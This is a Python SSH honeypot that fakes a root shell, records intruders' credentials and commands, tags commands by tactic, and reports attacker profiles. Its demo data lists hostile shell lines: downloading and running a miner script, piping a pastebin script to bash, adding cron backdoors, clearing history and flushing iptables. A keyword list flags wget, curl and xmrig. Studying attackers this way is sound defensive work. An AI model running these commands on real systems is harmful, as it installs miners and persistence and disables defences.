"""
SSH Honeypot Monitor
Simulates a low-interaction SSH honeypot, captures attacker TTPs,
logs credentials, commands, and generates attacker profiles.
Usage: python honeypot.py --help
"""

import socket
import threading
import time
import json
import random
import argparse
import hashlib
import ipaddress
from datetime import datetime
from collections import defaultdict, Counter
from pathlib import Path

try:
    import paramiko
    HAS_PARAMIKO = True
except ImportError:
    HAS_PARAMIKO = False


# ── Session recording ─────────────────────────────────────────────────────────

class HoneypotSession:
    def __init__(self, attacker_ip: str, attacker_port: int):
        self.id            = f"HP-{int(time.time()*1000) % 10**9}"
        self.attacker_ip   = attacker_ip
        self.attacker_port = attacker_port
        self.started       = datetime.now()
        self.ended         = None
        self.auth_attempts = []   # [{"user":..,"pass":..,"ts":..,"success":..}]
        self.commands      = []   # [{"cmd":..,"ts":..}]
        self.client_banner = ""
        self.tags          = []

    def log_auth(self, user: str, password: str, success: bool):
        self.auth_attempts.append({
            "user":      user,
            "password":  password,
            "pw_hash":   hashlib.sha256(password.encode()).hexdigest()[:16],
            "ts":        datetime.now().isoformat(),
            "success":   success,
        })

    def log_command(self, cmd: str):
        self.commands.append({
            "cmd": cmd.strip(),
            "ts":  datetime.now().isoformat(),
        })
        # Auto-tag interesting commands
        self._tag_command(cmd)

    def _tag_command(self, cmd: str):
        c = cmd.lower()
        patterns = [
            ("wget",         "download_tool"),
            ("curl",         "download_tool"),
            ("chmod",        "permission_change"),
            ("crontab",      "persistence"),
            ("systemctl",    "service_manipulation"),
            ("/etc/passwd",  "credential_access"),
            ("uname",        "recon"),
            ("id",           "recon"),
            ("whoami",       "recon"),
            ("cat /etc",     "recon"),
            ("iptables",     "defense_evasion"),
            ("history -c",   "defense_evasion"),
            ("base64",       "encoding"),
            (".sh",          "script_execution"),
            ("python",       "scripting"),
            ("perl",         "scripting"),
            ("rm -rf",       "destructive"),
            ("dd if",        "disk_operation"),
            ("cryptominer",  "cryptomining"),
            ("xmrig",        "cryptomining"),
            ("masscan",      "lateral_scanning"),
            ("nmap",         "lateral_scanning"),
        ]
        for pattern, tag in patterns:
            if pattern in c and tag not in self.tags:
                self.tags.append(tag)

    def close(self):
        self.ended = datetime.now()

    def to_dict(self) -> dict:
        duration = None
        if self.ended:
            duration = round((self.ended - self.started).total_seconds(), 2)
        return {
            "id":             self.id,
            "attacker_ip":    self.attacker_ip,
            "attacker_port":  self.attacker_port,
            "client_banner":  self.client_banner,
            "started":        self.started.isoformat(),
            "ended":          self.ended.isoformat() if self.ended else None,
            "duration_secs":  duration,
            "auth_attempts":  self.auth_attempts,
            "commands":       self.commands,
            "tags":           self.tags,
        }


# ── Attacker profile aggregator ───────────────────────────────────────────────

class AttackerProfile:
    """Aggregates all sessions from the same IP into an attacker profile."""

    def __init__(self, ip: str):
        self.ip       = ip
        self.sessions = []

    def add_session(self, session: HoneypotSession):
        self.sessions.append(session)

    @property
    def total_attempts(self):
        return sum(len(s.auth_attempts) for s in self.sessions)

    @property
    def top_credentials(self) -> list[tuple]:
        creds = Counter(
            (a["user"], a["password"])
            for s in self.sessions
            for a in s.auth_attempts
        )
        return creds.most_common(10)

    @property
    def all_commands(self) -> list[str]:
        return [c["cmd"] for s in self.sessions for c in s.commands]

    @property
    def all_tags(self) -> list[str]:
        tags = []
        for s in self.sessions:
            tags.extend(s.tags)
        return list(set(tags))

    def to_dict(self) -> dict:
        return {
            "ip":              self.ip,
            "session_count":   len(self.sessions),
            "total_auth_attempts": self.total_attempts,
            "top_credentials": [{"user": u, "pass": p, "count": c}
                                  for (u, p), c in self.top_credentials],
            "commands":        self.all_commands[:50],
            "ttp_tags":        self.all_tags,
        }


# ── Fake SSH server (paramiko-based) ─────────────────────────────────────────

if HAS_PARAMIKO:
    class FakeSSHServer(paramiko.ServerInterface):
        """Accepts all connections after a realistic delay, records credentials."""

        def __init__(self, session: HoneypotSession, accept_after: int = 3):
            self.session      = session
            self.accept_after = accept_after   # number of attempts before "success"
            self._attempts    = 0
            self.event        = threading.Event()

        def check_auth_password(self, username, password):
            self._attempts += 1
            success = (self._attempts >= self.accept_after)
            self.session.log_auth(username, password, success)
            if success:
                self.event.set()
                return paramiko.AUTH_SUCCESSFUL
            # Realistic delay to slow brute-forcers
            time.sleep(random.uniform(0.5, 1.5))
            return paramiko.AUTH_FAILED

        def check_channel_request(self, kind, chanid):
            if kind == "session":
                return paramiko.OPEN_SUCCEEDED
            return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED

        def check_channel_shell_request(self, channel):
            return True

        def check_channel_pty_request(self, channel, term, width, height, pixelwidth, pixelheight, modes):
            return True

        def get_allowed_auths(self, username):
            return "password"

    # Fake filesystem responses for common commands
    FAKE_RESPONSES = {
        "id":       "uid=0(root) gid=0(root) groups=0(root)",
        "whoami":   "root",
        "uname -a": "Linux ubuntu-server 5.15.0-88-generic #98-Ubuntu SMP x86_64 GNU/Linux",
        "ls":       "bin  boot  dev  etc  home  lib  lost+found  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var",
        "pwd":      "/root",
        "cat /etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
        "w":        " 14:22:01 up 47 days,  3:12,  1 user,  load average: 0.01, 0.05, 0.00\nUSER     TTY  FROM  LOGIN@  IDLE  JCPU  PCPU  WHAT\nroot  pts/0  10.0.0.1  14:20   0.00s  0.00s  0.00s -bash",
    }

    def handle_session(client_sock, client_addr, hp_logger, sessions, profiles):
        session = HoneypotSession(client_addr[0], client_addr[1])

        try:
            transport = paramiko.Transport(client_sock)
            transport.local_version = "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6"

            # Generate a host key for this run
            host_key = paramiko.RSAKey.generate(2048)
            transport.add_server_key(host_key)

            server = FakeSSHServer(session)
            transport.start_server(server=server)

            # Capture client banner
            session.client_banner = transport.remote_version or ""

            server.event.wait(30)   # wait up to 30s for auth success

            chan = transport.accept(20)
            if chan is None:
                return

            # Fake interactive shell
            chan.send(b"\r\nWelcome to Ubuntu 22.04.3 LTS (GNU/Linux 5.15.0-88-generic x86_64)\r\n\r\n")
            chan.send(b"root@ubuntu-server:~# ")

            buf = b""
            while True:
                data = chan.recv(256)
                if not data:
                    break
                buf += data
                if b"\r" in buf or b"\n" in buf:
                    cmd = buf.decode('utf-8', errors='ignore').strip().rstrip('\r\n')
                    buf = b""
                    if cmd in ("exit", "logout", "quit"):
                        chan.send(b"\r\nlogout\r\n")
                        break
                    session.log_command(cmd)
                    resp = FAKE_RESPONSES.get(cmd.lower(), f"-bash: {cmd}: command not found")
                    chan.send(f"\r\n{resp}\r\n".encode())
                    chan.send(b"root@ubuntu-server:~# ")

            chan.close()
            transport.close()

        except Exception:
            pass
        finally:
            session.close()
            sessions.append(session)
            ip = session.attacker_ip
            if ip not in profiles:
                profiles[ip] = AttackerProfile(ip)
            profiles[ip].add_session(session)
            hp_logger(session)


# ── Simulator (no paramiko needed) ───────────────────────────────────────────

COMMON_CREDS = [
    ("root", "root"), ("admin", "admin"), ("root", "123456"),
    ("root", "password"), ("ubuntu", "ubuntu"), ("pi", "raspberry"),
    ("admin", "1234"), ("root", "toor"), ("user", "user"),
    ("root", "admin"), ("root", ""), ("test", "test"),
]

ATTACK_SCRIPTS = [
    "wget http://185.220.101.47/miner.sh -O /tmp/.x && chmod +x /tmp/.x && /tmp/.x",
    "curl -s http://pastebin.com/raw/xyzabc123 | bash",
    "crontab -l; (crontab -l; echo '@reboot /tmp/.hidden &') | crontab -",
    "history -c && cat /dev/null > ~/.bash_history",
    "uname -a",
    "id",
    "cat /etc/passwd",
    "w",
    "ps aux | grep -v grep",
    "iptables -F",
    "echo '*/5 * * * * /tmp/backdoor' >> /etc/cron.d/syslog",
]

def simulate_attack(sessions: list, profiles: dict, hp_logger, count: int = 10):
    """Simulates realistic attacker sessions for demo/training."""
    attacker_ips = [f"45.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
                    for _ in range(3)]

    for i in range(count):
        ip     = random.choice(attacker_ips)
        port   = random.randint(30000, 60000)
        sess   = HoneypotSession(ip, port)
        sess.client_banner = random.choice([
            "SSH-2.0-libssh2_1.10.0", "SSH-2.0-OpenSSH_7.4",
            "SSH-2.0-JSCH-0.1.54", "SSH-2.0-paramiko_2.11.0"
        ])

        # Brute-force phase
        n_tries = random.randint(3, 20)
        for j in range(n_tries):
            user, pwd = random.choice(COMMON_CREDS)
            success = (j == n_tries - 1)
            sess.log_auth(user, pwd, success)

        # Post-auth commands (if "got in")
        n_cmds = random.randint(2, 8)
        for _ in range(n_cmds):
            sess.log_command(random.choice(ATTACK_SCRIPTS))

        sess.close()
        sessions.append(sess)
        if ip not in profiles:
            profiles[ip] = AttackerProfile(ip)
        profiles[ip].add_session(sess)
        hp_logger(sess)
        time.sleep(0.05)


# ── Reporting ─────────────────────────────────────────────────────────────────

SEV_TAGS = {"cryptomining", "lateral_scanning", "destructive", "persistence"}

def print_report(sessions: list, profiles: dict):
    print("\n" + "═" * 68)
    print("  HONEYPOT SESSION REPORT")
    print(f"  Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("═" * 68)
    print(f"  Total sessions : {len(sessions)}")
    print(f"  Unique IPs     : {len(profiles)}")

    all_creds = Counter(
        (a["user"], a["password"])
        for s in sessions for a in s.auth_attempts
    )
    print(f"\n  Top 10 Attempted Credentials:")
    print(f"  {'User':<15} {'Password':<20} Count")
    print("  " + "-" * 45)
    for (u, p), c in all_creds.most_common(10):
        print(f"  {u:<15} {p:<20} {c}")

    all_cmds = Counter(c["cmd"] for s in sessions for c in s.commands)
    if all_cmds:
        print(f"\n  Top Commands Observed:")
        for cmd, c in all_cmds.most_common(8):
            print(f"  {c:>4}x  {cmd[:70]}")

    all_tags = Counter(t for s in sessions for t in s.tags)
    if all_tags:
        print(f"\n  TTP Tags Observed:")
        for tag, c in all_tags.most_common():
            sev = "🔴" if tag in SEV_TAGS else "🟡"
            print(f"  {sev} {tag:<25} {c}x")

    print(f"\n  Attacker Profiles:")
    for ip, profile in sorted(profiles.items(),
                               key=lambda x: x[1].total_attempts, reverse=True):
        print(f"\n  IP: {ip}  ({profile.session_count} sessions, {profile.total_attempts} attempts)")
        print(f"    TTPs: {', '.join(profile.all_tags) or '—'}")
        if profile.top_credentials:
            u, p = profile.top_credentials[0][0]
            print(f"    Top cred: {u}/{p}")

    print("\n" + "═" * 68 + "\n")


def save_sessions(sessions: list, path: str):
    data = [s.to_dict() for s in sessions]
    with open(path, 'w') as f:
        json.dump(data, f, indent=2)
    print(f"  Sessions saved → {path}")


# ── Entry point ───────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(description="SSH Honeypot Monitor")
    parser.add_argument("--demo",   action="store_true", help="Simulate attacks (no real listener)")
    parser.add_argument("--listen", action="store_true", help="Start real SSH honeypot listener")
    parser.add_argument("--port",   type=int, default=2222, help="Port to listen on (default: 2222)")
    parser.add_argument("--json",   metavar="OUT",          help="Export sessions to JSON")
    args = parser.parse_args()

    sessions = []
    profiles = {}

    def hp_logger(s: HoneypotSession):
        n_auth = len(s.auth_attempts)
        n_cmd  = len(s.commands)
        sev    = "🔴" if s.tags & SEV_TAGS if isinstance(s.tags, set) else set(s.tags) & SEV_TAGS else "🟡" if s.commands else "🟢"
        print(f"  {sev} Session {s.id[:12]} from {s.attacker_ip} — "
              f"{n_auth} auth attempts, {n_cmd} commands, tags: {s.tags or '—'}")

    if args.demo:
        print("\n🍯 Honeypot Monitor — Demo Mode")
        print("   Simulating 10 attacker sessions...\n")
        simulate_attack(sessions, profiles, hp_logger, count=10)
        print_report(sessions, profiles)

    elif args.listen:
        if not HAS_PARAMIKO:
            print("  ⚠ paramiko not installed. Run: pip install paramiko")
            print("  Use --demo mode for simulation without a real listener.")
            return
        print(f"\n🍯 SSH Honeypot listening on port {args.port}")
        print("   Press Ctrl+C to stop and view report.\n")
        server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_sock.bind(("0.0.0.0", args.port))
        server_sock.listen(10)
        try:
            while True:
                client, addr = server_sock.accept()
                t = threading.Thread(
                    target=handle_session,
                    args=(client, addr, hp_logger, sessions, profiles),
                    daemon=True
                )
                t.start()
        except KeyboardInterrupt:
            print("\n\nStopping honeypot...")
            print_report(sessions, profiles)
    else:
        parser.print_help()

    if args.json and sessions:
        save_sessions(sessions, args.json)


if __name__ == "__main__":
    main()
